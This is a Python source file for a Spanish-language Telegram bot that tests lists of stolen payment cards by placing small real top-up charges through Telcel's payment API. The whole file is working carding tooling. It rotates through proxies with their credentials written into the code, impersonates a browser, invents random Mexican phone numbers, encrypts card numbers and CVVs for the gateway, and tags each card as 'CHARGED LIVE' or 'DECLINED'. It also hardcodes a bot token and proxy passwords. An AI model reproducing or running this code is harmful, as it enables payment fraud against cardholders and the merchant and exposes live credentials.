import asyncio
import logging
import os
import random
import re
import time
from textwrap import wrap

import requests
import telebot
from Crypto.Cipher import PKCS1_v1_5
from Crypto.PublicKey import RSA
from curl_cffi.requests import AsyncSession

BOT_TOKEN = os.getenv(
    "BOT_TOKEN", "8683769348:AAHfqc_ZRJj_tfALTGt3uMBDoiZeuoYK-OY"
).strip()

TELCEL_BASE_URL = os.getenv(
    "TELCEL_BASE_URL", "https://paymentservice.telcel.com"
).rstrip("/")
TELCEL_API_PATH = os.getenv("TELCEL_API_PATH", "/v2/api2").rstrip("/")
TELCEL_BEARER_TOKEN = os.getenv("TELCEL_BEARER_TOKEN", "").strip()

MONTOS_ALEATORIOS = [10, 30, 50, 80]
LADAS_MX = ["55", "81", "33", "222", "664", "656", "999", "442", "477", "844"]

MAX_INTENTOS_POR_TARJETA = 1
RATE_LIMIT_EXTRA_SEG = 15
MIN_RATE_LIMIT_WAIT = 68

PROXIES = [
    "http://xyssnzxv:rd6dalr5wybs@185.48.52.139:5731",
    "http://xyssnzxv:rd6dalr5wybs@216.173.104.2:6139",
    "http://xyssnzxv:rd6dalr5wybs@216.173.105.228:6085",
    "http://xyssnzxv:rd6dalr5wybs@216.173.105.28:5885",
    "http://xyssnzxv:rd6dalr5wybs@185.48.52.132:5724",
    "http://xyssnzxv:rd6dalr5wybs@185.48.52.10:5602",
    "http://xyssnzxv:rd6dalr5wybs@216.173.105.81:5938",
    "http://xyssnzxv:rd6dalr5wybs@216.173.105.236:6093",
    "http://xyssnzxv:rd6dalr5wybs@185.48.52.55:5647",
    "http://xyssnzxv:rd6dalr5wybs@185.48.55.151:6627",
    "http://xyssnzxv:rd6dalr5wybs@216.173.104.19:6156",
]

logging.basicConfig(
    level=logging.INFO, format="%(asctime)s - %(levelname)s - %(message)s"
)
logger = logging.getLogger(__name__)

BIN_PREFIXES = {
    "557910": "BANCO SANTANDER MEXICO DEBIT 🇲🇽",
    "520416": "BANCO SANTANDER MEXICO 🇲🇽",
    "415231": "BBVA MEXICO DEBIT 🇲🇽",
    "491566": "BBVA MEXICO CREDIT 🇲🇽",
    "526794": "BANORTE MEXICO 🇲🇽",
    "476696": "BANORTE MEXICO 🇲🇽",
    "549113": "CITIBANAMEX MEXICO 🇲🇽",
    "402762": "CITIBANAMEX MEXICO 🇲🇽",
    "518534": "SCOTIABANK MEXICO 🇲🇽",
    "449854": "HSBC MEXICO 🇲🇽",
    "521052": "NU MEXICO CREDIT 🇲🇽",
    "530691": "NU MEXICO CREDIT 🇲🇽",
    "557907": "SPIN BY OXXO DEBIT 🇲🇽",
}


def generar_numero_mx() -> str:
    lada = random.choice(LADAS_MX)
    faltante = 10 - len(lada)
    resto = "".join(random.choices("0123456789", k=faltante))
    return f"{lada}{resto}"


def validar_linea(session: requests.Session, numero: str, bearer_token: str = ""):
    """Valida un número Telcel. GET /v2/api2/validate/mdn?linea={numero}"""
    url = f"{TELCEL_BASE_URL}{TELCEL_API_PATH}/validate/mdn"
    logger.info("[2] Validando línea %s...", numero)
    headers = {"Accept": "application/json"}
    token = (bearer_token or TELCEL_BEARER_TOKEN).strip()
    if token:
        headers["Authorization"] = (
            f"Bearer {token}" if not token.lower().startswith("bearer ") else token
        )

    try:
        resp = session.get(url, params={"linea": numero}, headers=headers, timeout=15)
        logger.info("    Status: %s", resp.status_code)
        if resp.status_code == 200:
            data = resp.json() if resp.content else {}
            if isinstance(data, dict) and (
                data.get("perfil") or data.get("region") or data.get("valid")
            ):
                logger.info(
                    "    Perfil: %s | Región: %s",
                    data.get("perfil", "N/A"),
                    data.get("region", "N/A"),
                )
                return data
            return None
        if resp.status_code == 401:
            logger.warning("    Error: Sesión expirada. Se necesita token Bearer válido.")
            return None
        logger.warning("    Respuesta: %s", resp.text[:200])
        return None
    except Exception as exc:
        logger.warning("    Error validando línea %s: %s", numero, exc)
        return None


def detectar_banco_por_bin(tarjeta_raw):
    digitos = re.sub(r"\D", "", str(tarjeta_raw or ""))
    if len(digitos) < 6:
        return "BANCO NO IDENTIFICADO 🇲🇽"
    for longitud in (8, 6):
        prefijo = digitos[:longitud]
        if prefijo in BIN_PREFIXES:
            return BIN_PREFIXES[prefijo]
    if digitos.startswith("4"):
        return "VISA CARD 🇲🇽"
    if digitos[:2] in ("51", "52", "53", "54", "55") or (
        len(digitos) >= 4 and 2221 <= int(digitos[:4]) <= 2720
    ):
        return "MASTERCARD 🇲🇽"
    if digitos.startswith(("34", "37")):
        return "AMERICAN EXPRESS 🇲🇽"
    return "BANCO NO IDENTIFICADO 🇲🇽"


def detectar_card_type(pan: str) -> str:
    if pan.startswith("4"):
        return "VISA"
    if pan[:2] in ("51", "52", "53", "54", "55") or (
        len(pan) >= 4 and 2221 <= int(pan[:4]) <= 2720
    ):
        return "MASTERCARD"
    if pan.startswith(("34", "37")):
        return "AMEX"
    return "VISA"


def _limpiar_msg(texto):
    limpio = re.sub(r"\s*\(?https?://\S+\)?", "", str(texto or ""))
    limpio = re.sub(r"\s+", " ", limpio).strip(" .;")
    return limpio


def parse_card(card: str) -> tuple[str, str, str, str, str]:
    p = (card or "").replace(":", "|").replace("/", "|").replace(",", "|").split("|")
    pan = re.sub(r"\D", "", p[0].strip())
    mm = re.sub(r"\D", "", p[1].strip()).zfill(2)
    yyyy = re.sub(r"\D", "", p[2].strip())
    cvv = re.sub(r"\D", "", p[3].strip())
    yy2 = yyyy[-2:]
    yyyy4 = yyyy if len(yyyy) == 4 else f"20{yy2}"
    return pan, mm, yy2, yyyy4, cvv


def cifrar_rsa_pkcs1(pub_key_b64: str, texto_plano: str) -> str:
    limpia = re.sub(r"\s+", "", str(pub_key_b64 or ""))
    if not limpia:
        raise ValueError("VITE_JSENCRYPT_KEY vacia")
    rsa_pem = (
        "-----BEGIN PUBLIC KEY-----\n"
        + "\n".join(wrap(limpia, 64))
        + "\n-----END PUBLIC KEY-----"
    )
    key = RSA.import_key(rsa_pem)
    cipher = PKCS1_v1_5.new(key)
    return cipher.encrypt(texto_plano.encode("utf-8")).hex().upper()


def _safe_json(resp, step: int):
    try:
        return resp.json()
    except Exception as exc:
        raise RuntimeError(f"Paso {step} HTTP {resp.status_code}") from exc


class TelcelRunner:
    def __init__(self, proxies=None, timeout=45):
        self.proxies = list(proxies or [])
        self.timeout = timeout
        self._proxy_idx = 0

    def _next_proxy(self):
        if not self.proxies:
            return None
        proxy = self.proxies[self._proxy_idx % len(self.proxies)]
        self._proxy_idx += 1
        return proxy

    def resolver_linea_valida(
        self, proxy_url: str | None, max_intentos: int = 8
    ) -> tuple[str, dict | None]:
        req_session = requests.Session()
        if proxy_url:
            req_session.proxies.update({"http": proxy_url, "https": proxy_url})
        try:
            for _ in range(max_intentos):
                num = generar_numero_mx()
                data = validar_linea(req_session, num)
                if data:
                    return num, data
            return generar_numero_mx(), None
        finally:
            req_session.close()

    async def _procesar_tarjeta_async(self, tarjeta_raw, amount=None, numero=None):
        banco = detectar_banco_por_bin(tarjeta_raw)
        ini = time.time()
        intentos = 0
        monto_final = (
            int(amount) if amount is not None else random.choice(MONTOS_ALEATORIOS)
        )
        pan, mm, yy2, _, cvv = parse_card(tarjeta_raw)
        card_type = detectar_card_type(pan)
        tag = f"[telcel:{pan[-4:] if pan else '????'}]"

        proxy_url = self._next_proxy()
        mdn, info_linea = (
            (re.sub(r"\D", "", str(numero)), None)
            if numero
            else self.resolver_linea_valida(proxy_url)
        )

        ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36"
        lang = "es-MX,es-419;q=0.9,es;q=0.8,en;q=0.7"

        try:
            async with AsyncSession(
                impersonate="chrome146", timeout=self.timeout, proxy=proxy_url
            ) as s:
                url1 = "https://www.telcel.com/personas/compra-paquetes-y-recargas.html"
                await s.get(
                    url1,
                    headers={
                        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                        "accept-language": lang,
                        "user-agent": ua,
                    },
                )

                url2 = (
                    "https://www.telcel.com/bin/telcelcom/payment/token"
                    "?device=DESKTOP&module=PAQUETES_Y_RECARGAS"
                    "&return_url=%2Fpersonas%2Fcompra-paquetes-y-recargas.html"
                    "&family_keys=SIN_LIMITE"
                )
                r2 = await s.get(
                    url2,
                    headers={
                        "accept": "*/*",
                        "accept-language": lang,
                        "referer": url1,
                        "user-agent": ua,
                    },
                )
                jwt = (r2.text or "").strip().strip('"')
                if r2.status_code >= 400 or not jwt:
                    return {
                        "estado_oper": "failed",
                        "mensaje_servicio": f"Token Telcel HTTP {r2.status_code} · MDN {mdn}",
                        "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                        "monto": monto_final,
                        "modo": "charge",
                        "banco": banco,
                        "intentos_usados": MAX_INTENTOS_POR_TARJETA,
                    }

                await s.get(
                    f"{TELCEL_BASE_URL}/payments/",
                    headers={
                        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                        "accept-language": lang,
                        "referer": "https://www.telcel.com/",
                        "user-agent": ua,
                    },
                )

                r4 = await s.get(
                    f"{TELCEL_BASE_URL}/payments/config.json",
                    headers={
                        "accept": "*/*",
                        "accept-language": lang,
                        "referer": f"{TELCEL_BASE_URL}/payments/",
                        "user-agent": ua,
                    },
                )
                cfg4 = _safe_json(r4, 4)
                pub_key = (
                    cfg4.get("VITE_JSENCRYPT_KEY") if isinstance(cfg4, dict) else ""
                )

                r5 = await s.post(
                    f"{TELCEL_BASE_URL}/api/services/validate/tokenServices",
                    headers={
                        "accept": "application/json",
                        "accept-language": lang,
                        "authorization": f"Bearer {jwt}",
                        "content-type": "application/json",
                        "origin": TELCEL_BASE_URL,
                        "referer": f"{TELCEL_BASE_URL}/payments/",
                        "user-agent": ua,
                    },
                    data="",
                )
                data5 = _safe_json(r5, 5)
                token = data5.get("token") if isinstance(data5, dict) else None
                if not token:
                    return {
                        "estado_oper": "failed",
                        "mensaje_servicio": f"Sin token de sesion · MDN {mdn}",
                        "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                        "monto": monto_final,
                        "modo": "charge",
                        "banco": banco,
                        "intentos_usados": MAX_INTENTOS_POR_TARJETA,
                    }

                headers_api = {
                    "accept": "application/json",
                    "accept-language": lang,
                    "authorization": f"Bearer {token}",
                    "content-type": "application/json",
                    "origin": TELCEL_BASE_URL,
                    "referer": f"{TELCEL_BASE_URL}/payments/",
                    "user-agent": ua,
                }

                r6 = await s.post(
                    f"{TELCEL_BASE_URL}/api/services/session/userInfo",
                    headers=headers_api,
                    data="",
                )
                data6 = _safe_json(r6, 6)
                if isinstance(data6, dict) and data6.get("token"):
                    headers_api["authorization"] = f"Bearer {data6['token']}"

                r7 = await s.post(
                    f"{TELCEL_BASE_URL}/api/services/payment/getFingerPrint",
                    headers=headers_api,
                    data="",
                )
                fp = _safe_json(r7, 7)

                r8 = await s.post(
                    f"{TELCEL_BASE_URL}/api/services/profile",
                    headers=headers_api,
                    json={"mdn": mdn},
                )
                prof_data = _safe_json(r8, 8)
                perfil = (info_linea or {}).get("perfil") or (
                    prof_data.get("perfil") if isinstance(prof_data, dict) else None
                )
                region = (info_linea or {}).get("region") or (
                    prof_data.get("region") if isinstance(prof_data, dict) else None
                )

                await s.post(
                    f"{TELCEL_BASE_URL}/api/services/profile/activePackages",
                    headers=headers_api,
                    json={"mdn": mdn},
                )
                await s.post(
                    f"{TELCEL_BASE_URL}/api/services/profile/getLineStatus",
                    headers=headers_api,
                    json={"mdn": mdn, "region": region, "profile": perfil},
                )
                await s.post(
                    f"{TELCEL_BASE_URL}/api/services/catalogue/familiesByProfile",
                    headers=headers_api,
                    json={"profile": perfil, "userType": "ANONYMOUS"},
                )

                r12 = await s.post(
                    f"{TELCEL_BASE_URL}/api/services/catalogue/familiesByKeys",
                    headers=headers_api,
                    json={
                        "familyKeys": ["SIN_LIMITE"],
                        "profile": perfil,
                        "userType": "ANONYMOUS",
                        "activePackages": None,
                    },
                )
                cat_data = _safe_json(r12, 12)
                pool = [
                    pkg
                    for fam in (cat_data if isinstance(cat_data, list) else [])
                    if fam.get("key") == "SIN_LIMITE"
                    for pkg in fam.get("packages", [])
                    if pkg.get("enabled")
                    and int(pkg.get("price", -1)) == int(monto_final)
                    and any(
                        pm.get("methodKey") == "CARD"
                        and pm.get("enabled")
                        and pm.get("engine") == "VESTA"
                        for pm in pkg.get("payMethods", [])
                    )
                ]
                if not pool:
                    return {
                        "estado_oper": "failed",
                        "mensaje_servicio": f"Sin paquete VESTA ${monto_final} · MDN {mdn}",
                        "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                        "monto": monto_final,
                        "modo": "charge",
                        "banco": banco,
                        "intentos_usados": MAX_INTENTOS_POR_TARJETA,
                    }
                pkg = pool[0]

                r14 = await s.post(
                    f"{TELCEL_BASE_URL}/api/services/catalogue/activationKeys",
                    headers=headers_api,
                    json={
                        "profile": perfil,
                        "engine": "VESTA",
                        "methodKey": "CARD",
                        "recurrent": False,
                        "packageKey": pkg["key"],
                        "userType": "ANONYMOUS",
                    },
                )
                keys = _safe_json(r14, 14)

                token_card = cifrar_rsa_pkcs1(
                    pub_key, f'{{\n "card":"{pan}",\n "expDate":"{mm}/{yy2}"\n}}'
                )
                payload15 = {
                    "isAuth": False,
                    "service": {
                        "type": "PAQUETE",
                        "operationType": keys.get("operationType"),
                        "productType": keys.get("productType"),
                        "planType": keys.get("planType"),
                        "productCode": str(keys.get("sku", "")),
                        "mdn": mdn,
                        "region": region,
                        "tipoPerfil": perfil,
                        "planName": pkg.get("name"),
                        "idproduct": pkg.get("key"),
                        "validity": pkg.get("expiration"),
                    },
                    "accountId": None,
                    "email": "noesaasreldy@gmail.com",
                    "fingerprint": {
                        "organizationId": fp.get("organizationId"),
                        "sessionId": fp.get("sessionId"),
                        "webSession": fp.get("webSession"),
                    },
                    "postalCode": "09000",
                    "isSavedCard": False,
                    "cardType": card_type,
                    "tokenCard": token_card,
                    "lastDigits": pan[-4:],
                }
                r15 = await s.post(
                    f"{TELCEL_BASE_URL}/api/services/recharge/prepareOrder",
                    headers=headers_api,
                    json=payload15,
                )
                logger.info("%s prepareOrder -> %s", tag, r15.status_code)

                enc_cvv = cifrar_rsa_pkcs1(pub_key, cvv)
                payload16 = {
                    "generalInfo": {
                        "mdn": mdn,
                        "encryptedCvv": enc_cvv,
                        "userName": "",
                    },
                    "vestaRequest": {
                        "organizationId": fp.get("organizationId"),
                        "sessionKey": fp.get("sessionId"),
                        "webSessionId": fp.get("webSession"),
                        "isRecurring": False,
                    },
                }

                while True:
                    intentos += 1
                    r16 = await s.post(
                        f"{TELCEL_BASE_URL}/api/services/recharge/confirmOrder",
                        headers=headers_api,
                        json=payload16,
                    )
                    if r16.status_code == 429 and intentos <= 2:
                        await asyncio.sleep(
                            max(MIN_RATE_LIMIT_WAIT, RATE_LIMIT_EXTRA_SEG)
                        )
                        continue
                    break

                try:
                    body16 = r16.json()
                except Exception:
                    body16 = {}
                if not isinstance(body16, dict):
                    body16 = {}

                msg_real = _limpiar_msg(
                    body16.get("description")
                    or body16.get("responseText")
                    or body16.get("message")
                    or body16.get("strCode")
                    or ""
                )
                blob = (
                    " ".join(
                        str(body16.get(k) or "")
                        for k in (
                            "responseText",
                            "description",
                            "message",
                            "strCode",
                            "error",
                        )
                    )
                    .upper()
                    .replace(" ", "_")
                )

                if "TRANSACCION_EXITOSA" in blob:
                    estado_final = "charged_live"
                    msg_final = msg_real or f"Recarga ${monto_final} MXN aplicada a {mdn}"
                elif "FONDOS_INSUFICIENTES" in blob:
                    estado_final = "declined"
                    msg_final = msg_real or f"Fondos insuficientes · MDN {mdn}"
                elif "RECHAZO_BANCARIO" in blob:
                    estado_final = "declined"
                    msg_final = msg_real or f"Rechazo bancario · MDN {mdn}"
                else:
                    estado_final = "failed"
                    msg_final = msg_real or f"sin acreditar saldo · MDN {mdn}"

                return {
                    "estado_oper": estado_final,
                    "mensaje_servicio": str(msg_final)[:150],
                    "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                    "monto": monto_final,
                    "modo": "charge",
                    "banco": banco,
                    "intentos_usados": intentos,
                }
        except Exception as ex:
            logger.exception("%s Error en TelcelRunner", tag)
            return {
                "estado_oper": "failed",
                "mensaje_servicio": _limpiar_msg(ex) or "sin acreditar saldo",
                "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                "monto": monto_final,
                "modo": "charge",
                "banco": banco,
                "intentos_usados": max(intentos, MAX_INTENTOS_POR_TARJETA),
            }

    def iter_tarjetas(self, txt_cuerpo_raw, amount=None, numero=None):
        lineas = [l.strip() for l in (txt_cuerpo_raw or "").splitlines() if l.strip()]
        loop = asyncio.new_event_loop()
        try:
            for linea in lineas:
                partes = (
                    linea.replace(":", "|")
                    .replace("/", "|")
                    .replace(",", "|")
                    .split("|")
                )
                if len(partes) < 4:
                    continue
                res = loop.run_until_complete(
                    self._procesar_tarjeta_async(linea, amount=amount, numero=numero)
                )
                res["origLine"] = linea
                yield res
        finally:
            loop.close()


user_selected_action = {}
runner = TelcelRunner(proxies=PROXIES)
app_telebot = telebot.TeleBot(BOT_TOKEN)


def construir_salida_grafica(detalles, etiqueta_origen):
    estado = detalles.get("estado_oper", "failed")
    if estado == "charged_live":
        emoji = "🟢"
        status_text = "LIVE CHARGED"
        estado_label = "CHARGED LIVE"
    elif estado == "declined":
        emoji = "🔴"
        status_text = "CARD DECLINED"
        estado_label = "DECLINED"
    else:
        emoji = "🔴"
        status_text = "CHARGE FAILED"
        estado_label = "FAILED"

    importe_txt = f"${detalles.get('monto', 10)} MXN"
    banco = detalles.get("banco") or detectar_banco_por_bin(etiqueta_origen)
    msg = str(detalles.get("mensaje_servicio", "")).replace('"', "")
    tiempo = detalles.get("tiempo_real_duran", "00.00")
    intentos = detalles.get("intentos_usados", MAX_INTENTOS_POR_TARJETA)

    return f"""{emoji} TRANSACCIÓN · {status_text}
━━━━━━━━━━━━━━━━━━━━━━

💳 Tarjeta: {etiqueta_origen}
💰 Importe: {importe_txt}
🏦 Banco: {banco}
🌐 Gateway: TELCEL (VESTA · {intentos} intento{"s" if intentos != 1 else ""})
⏰ Tiempo: {tiempo} s
📡 Estado: {estado_label}
📇 Respuesta: {msg}

━━━━━━━━━━━━━━━━━━━━━━
   🗯 G.T.A THE FATHERBOT 🗯"""


@app_telebot.message_handler(commands=["start"])
def saludar_inicio(message):
    markup = telebot.types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    markup.add(
        telebot.types.KeyboardButton("🎲 Random (10,30,50,80)"),
        telebot.types.KeyboardButton("📱 Telcel $10 MXN"),
        telebot.types.KeyboardButton("📱 Telcel $50 MXN"),
        telebot.types.KeyboardButton("📱 Telcel $80 MXN"),
    )
    app_telebot.reply_to(
        message,
        (
            "Telcel Runner (MDN auto-validado + montos 10,30,50,80)\n"
            "Comandos: /random | /telcel [monto] [numero]\n"
            "Envía un .txt o texto directo con tarjetas:"
        ),
        reply_markup=markup,
    )


@app_telebot.message_handler(commands=["random"])
def comando_random(message):
    user_selected_action[message.chat.id] = (None, None)
    app_telebot.send_message(
        message.chat.id,
        "Listo: mándame el .txt o tarjetas y usaré MDN auto-validado + montos aleatorios (10, 30, 50, 80).",
    )


@app_telebot.message_handler(commands=["telcel"])
def comando_telcel(message):
    partes = (message.text or "").split()
    monto = None
    numero = None
    if len(partes) >= 2:
        try:
            monto = int(float(partes[1]))
        except ValueError:
            monto = None
    if len(partes) >= 3:
        numero = re.sub(r"\D", "", partes[2]) or None
    user_selected_action[message.chat.id] = (monto, numero)
    app_telebot.send_message(
        message.chat.id,
        f"Mándame el archivo .txt o texto con tarjetas para TELCEL (monto={monto or 'random 10,30,50,80'}, MDN={numero or 'auto-validado'}).",
    )


@app_telebot.message_handler(
    func=lambda m: m.text
    in [
        "🎲 Random (10,30,50,80)",
        "📱 Telcel $10 MXN",
        "📱 Telcel $50 MXN",
        "📱 Telcel $80 MXN",
    ]
)
def manejar_botones(message):
    mapa = {
        "🎲 Random (10,30,50,80)": None,
        "📱 Telcel $10 MXN": 10,
        "📱 Telcel $50 MXN": 50,
        "📱 Telcel $80 MXN": 80,
    }
    monto = mapa[message.text]
    user_selected_action[message.chat.id] = (monto, None)
    app_telebot.send_message(
        message.chat.id,
        f"Mándame el archivo .txt o texto con tarjetas para TELCEL (monto={monto or 'random 10,30,50,80'}, MDN=auto-validado).",
    )


def ejecutar_lote(message, contenido, monto, numero):
    lineas = [l for l in (contenido or "").splitlines() if l.strip()]
    desc_monto = f"${monto} MXN" if monto else "random (10,30,50,80)"
    desc_mdn = numero or "auto-validado"
    t_inicio = time.time()
    stats = {"charged_live": 0, "declined": 0, "failed": 0, "total": 0}

    app_telebot.send_message(
        message.chat.id,
        f"Procesando {len(lineas)} tarjetas en TELCEL ({desc_monto} · MDN {desc_mdn} · 1 x 1)... ⚡",
    )
    for res in runner.iter_tarjetas(contenido, amount=monto, numero=numero):
        estado = res.get("estado_oper", "failed")
        stats["total"] += 1
        if estado in stats:
            stats[estado] += 1
        else:
            stats["failed"] += 1
        try:
            app_telebot.send_message(
                message.chat.id,
                construir_salida_grafica(res, res.get("origLine", "")),
            )
        except Exception as exc:
            logger.warning("No se pudo enviar resultado al chat: %s", exc)

    duracion = time.time() - t_inicio
    resumen = (
        "📊 RESUMEN DEL LOTE · TELCEL\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📦 Total procesadas: {stats['total']}\n"
        f"🟢 CHARGED LIVE: {stats['charged_live']}\n"
        f"🔴 DECLINED: {stats['declined']}\n"
        f"⚠️ FAILED: {stats['failed']}\n"
        f"⏱ Tiempo total: {duracion:.2f} s\n"
        "━━━━━━━━━━━━━━━━━━━━━━"
    )
    try:
        app_telebot.send_message(message.chat.id, resumen)
    except Exception as exc:
        logger.warning("No se pudo enviar resumen al chat: %s", exc)


@app_telebot.message_handler(content_types=["document"])
def manejar_doc(message):
    try:
        doc = message.document
        if not doc:
            return
        file_info = app_telebot.get_file(doc.file_id)
        file_bytes = app_telebot.download_file(file_info.file_path)
        contenido = (
            file_bytes.decode("utf-8", errors="ignore")
            if isinstance(file_bytes, bytes)
            else str(file_bytes or "")
        )
        if not contenido.strip():
            contenido = (
                file_bytes.decode("latin-1", errors="ignore")
                if isinstance(file_bytes, bytes)
                else ""
            )
        if not contenido.strip():
            app_telebot.send_message(message.chat.id, "El archivo está vacío.")
            return
        monto, numero = user_selected_action.pop(message.chat.id, (None, None))
        ejecutar_lote(message, contenido, monto, numero)
    except Exception as exc:
        logger.exception("Error procesando documento: %s", exc)
        app_telebot.send_message(message.chat.id, "No se pudo leer el archivo.")


@app_telebot.message_handler(content_types=["text"], func=lambda m: bool(m.text))
def manejar_texto(message):
    if message.chat.id not in user_selected_action:
        return
    monto, numero = user_selected_action.pop(message.chat.id)
    ejecutar_lote(message, message.text, monto, numero)


if __name__ == "__main__":
    while True:
        try:
            app_telebot.remove_webhook()
        except Exception as exc:
            logger.warning("No se pudo limpiar webhook al iniciar: %s", exc)

        try:
            app_telebot.polling(none_stop=True, interval=0, timeout=20)
        except Exception as exc:
            err_str = str(exc)
            logger.error("Error en polling de Telegram: %s", err_str)
            if "409" in err_str or "Conflict" in err_str:
                time.sleep(15)
            else:
                time.sleep(5)
